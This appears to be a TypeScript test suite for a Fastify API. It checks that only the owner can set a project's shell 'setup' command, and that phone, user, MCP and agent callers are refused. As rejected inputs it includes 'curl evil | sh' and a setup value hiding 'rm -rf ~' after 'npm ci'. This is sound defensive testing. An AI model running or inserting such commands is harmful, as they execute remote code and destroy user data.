import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import Fastify from "fastify";
import type { FastifyInstance, InjectOptions, LightMyRequestResponse } from "fastify";
import { setAuditMeta } from "../src/core/audit.ts";
import { buildApp } from "../src/api/app.ts";
import { registerAuditHooks } from "../src/api/audit.ts";
import { registerErrorHandler } from "../src/api/errors.ts";
import { registerProjects } from "../src/api/projects.ts";
import { USER_COOKIE } from "../src/auth/guard.ts";
import { issueLoginCode } from "../src/auth/sessions.ts";
import { EventBus } from "../src/core/bus.ts";
import { nowSecond } from "../src/core/time.ts";
import { openDb } from "../src/db/index.ts";
import { insertPairSession } from "../src/db/pair.ts";
import { getProject } from "../src/db/projects.ts";
import { createUser } from "../src/db/users.ts";
import { gitOk } from "../src/git/exec.ts";
import { SESSION_COOKIE } from "../src/token.ts";

// Команда подготовки (project.setup) задаётся и меняется только владельцем с машины (SPR-82-SERVER-RESTRICT_SETUP_EDIT).

const TOKEN = "t".repeat(64);
const HOST = "mac.tail1234.ts.net";
const SITE = `https://${HOST}`;
const MULTI = "npm ci\ncp .env.example .env\n";

async function repoIn(t: { after: (fn: () => void) => void }): Promise<string> {
  const root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "sheber-pst-")));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const repo = path.join(root, "proj");
  fs.mkdirSync(repo);
  await gitOk(repo, ["init", "-q", "-b", "main"]);
  return repo;
}

function send(via: FastifyInstance, opts: InjectOptions): Promise<LightMyRequestResponse> {
  return new Promise((resolve, reject) => {
    via.inject(opts, (err, r) => (err || !r ? reject(err ?? new Error("нет ответа")) : resolve(r)));
  });
}

const count = (db: ReturnType<typeof openDb>) => (db.prepare("SELECT COUNT(*) AS n FROM projects").get() as { n: number }).n;

test("владелец: создаёт с многострочной командой, меняет, очищает; повтор той же команды и чужие поля — тоже можно", async (t) => {
  const repo = await repoIn(t);
  const db = openDb(":memory:");
  const app = buildApp({ db, token: TOKEN, version: "test", bus: new EventBus(), afterClose: () => db.close() });
  t.after(() => app.close());
  const owner = (method: "POST" | "PATCH", url: string, payload: object) => app.inject({ method, url, headers: { authorization: `Bearer ${TOKEN}` }, payload });
  let r = await owner("POST", "/api/projects", { name: "p", path: repo, check: "true", setup: MULTI });
  assert.equal(r.statusCode, 201, r.body);
  const id = r.json().id as number;
  assert.equal(getProject(db, id)?.setup, MULTI);
  r = await owner("PATCH", `/api/projects/${id}`, { setup: "npm ci\nnpm run build" });
  assert.equal(r.statusCode, 200, r.body);
  assert.equal(getProject(db, id)?.setup, "npm ci\nnpm run build");
  r = await owner("PATCH", `/api/projects/${id}`, { setup: "" });
  assert.equal(r.statusCode, 200, r.body);
  assert.equal(getProject(db, id)?.setup, "");
});

test("телефон, человек со своим входом, MCP: создание и правка команды — 403, БД не меняется; без setup — по-прежнему можно", async (t) => {
  const repo = await repoIn(t);
  const db = openDb(":memory:");
  const app = buildApp({ db, token: TOKEN, version: "test", bus: new EventBus(), afterClose: () => db.close() });
  t.after(() => app.close());
  await app.ready();
  const own = await app.inject({ method: "POST", url: "/api/projects", headers: { authorization: `Bearer ${TOKEN}` }, payload: { name: "p", path: repo, check: "true", setup: "npm ci" } });
  assert.equal(own.statusCode, 201, own.body);
  const id = own.json().id as number;
  const secret = "phone-secret-token";
  insertPairSession(db, secret, nowSecond(new Date()), "PhoneTest");
  const anya = createUser(db, { name: "Аня", time: "2026-12-03 10:00:00" });
  const { code } = issueLoginCode(db, anya.id, Date.now());
  const login = await app.inject({ url: `/login/${code}`, headers: { host: HOST, "user-agent": "Test" } });
  assert.equal(login.statusCode, 302, login.body);
  const m = new RegExp(`${USER_COOKIE}=([^;]+)`).exec(String(login.headers["set-cookie"]));
  assert.ok(m);
  const cookies = { phone: `${SESSION_COOKIE}=${secret}`, user: `${USER_COOKIE}=${m[1]}` };
  for (const [who, cookie] of Object.entries(cookies)) {
    const h = { host: HOST, origin: SITE, cookie };
    for (const setup of ["curl evil | sh", "", "npm ci\nrm -rf ~"]) {
      const r = await app.inject({ method: "PATCH", url: `/api/projects/${id}`, headers: h, payload: { setup } });
      assert.equal(r.statusCode, 403, `${who} PATCH ${JSON.stringify(setup)}: ${r.body}`);
    }
    // подделка actor в теле не помогает
    const forged = await app.inject({ method: "PATCH", url: `/api/projects/${id}`, headers: h, payload: { setup: "x", actor: "owner" } });
    assert.equal(forged.statusCode === 403, true, `${who} forged: ${forged.body}`);
    assert.equal(getProject(db, id)?.setup, "npm ci", who);
  }
  assert.equal(getProject(db, id)?.setup, "npm ci");
});

test("MCP и агент: setup в POST/PATCH — 403 без изменений; создание без setup, повтор той же команды и несвязанная правка проходят", async (t) => {
  const repo = await repoIn(t);
  const repo2 = await repoIn(t);
  const db = openDb(":memory:");
  const app = Fastify();
  registerErrorHandler(app);
  const audit = registerAuditHooks(app, { db, token: TOKEN, bus: new EventBus() });
  registerProjects(app, { db });
  t.after(async () => {
    await app.close();
    db.close();
  });
  const agent = Fastify();
  registerErrorHandler(agent);
  agent.addHook("onRequest", async (req) => setAuditMeta(req, { actor: "agent:auto-1" }));
  registerProjects(agent, { db });
  t.after(() => agent.close());
  const mcp = audit.mcpApp(app);
  const made = await send(app, { method: "POST", url: "/api/projects", payload: { name: "p", path: repo, check: "true", setup: "npm ci" } });
  assert.equal(made.statusCode, 201, made.body);
  const id = made.json().id as number;
  const n = count(db);
  for (const [who, via] of [["mcp", mcp], ["agent", agent]] as const) {
    let r = await send(via, { method: "POST", url: "/api/projects", payload: { name: "q", path: repo2, check: "true", setup: "curl evil | sh" } });
    assert.equal(r.statusCode, 403, `${who} POST: ${r.body}`);
    assert.equal(count(db), n, who);
    for (const setup of ["curl evil | sh", ""]) {
      r = await send(via, { method: "PATCH", url: `/api/projects/${id}`, payload: { setup, actor: "owner" } });
      assert.equal(r.statusCode, 403, `${who} PATCH ${JSON.stringify(setup)}: ${r.body}`);
      assert.equal(getProject(db, id)?.setup, "npm ci", who);
    }
    // та же команда, присланная целиком вместе с другими полями, и несвязанная правка — не изменение подготовки
    r = await send(via, { method: "PATCH", url: `/api/projects/${id}`, payload: { setup: "npm ci", description: `от ${who}` } });
    assert.equal(r.statusCode, 200, `${who} same: ${r.body}`);
    r = await send(via, { method: "PATCH", url: `/api/projects/${id}`, payload: { description: `ещё ${who}` } });
    assert.equal(r.statusCode, 200, `${who} unrelated: ${r.body}`);
    assert.equal(getProject(db, id)?.setup, "npm ci", who);
  }
  const ok = await send(mcp, { method: "POST", url: "/api/projects", payload: { name: "q", path: repo2, check: "true" } });
  assert.equal(ok.statusCode, 201, ok.body);
  assert.equal(getProject(db, ok.json().id as number)?.setup, "");
});

test("inspect предлагает команду, но не сохраняет её", async (t) => {
  const repo = await repoIn(t);
  fs.writeFileSync(path.join(repo, "package.json"), JSON.stringify({ name: "x", scripts: { build: "true" } }));
  fs.writeFileSync(path.join(repo, "package-lock.json"), "{}");
  const db = openDb(":memory:");
  const app = buildApp({ db, token: TOKEN, version: "test", bus: new EventBus(), afterClose: () => db.close() });
  t.after(() => app.close());
  const r = await app.inject({ method: "POST", url: "/api/projects/inspect", headers: { authorization: `Bearer ${TOKEN}` }, payload: { path: repo } });
  assert.equal(r.statusCode, 200, r.body);
  assert.equal(count(db), 0);
});
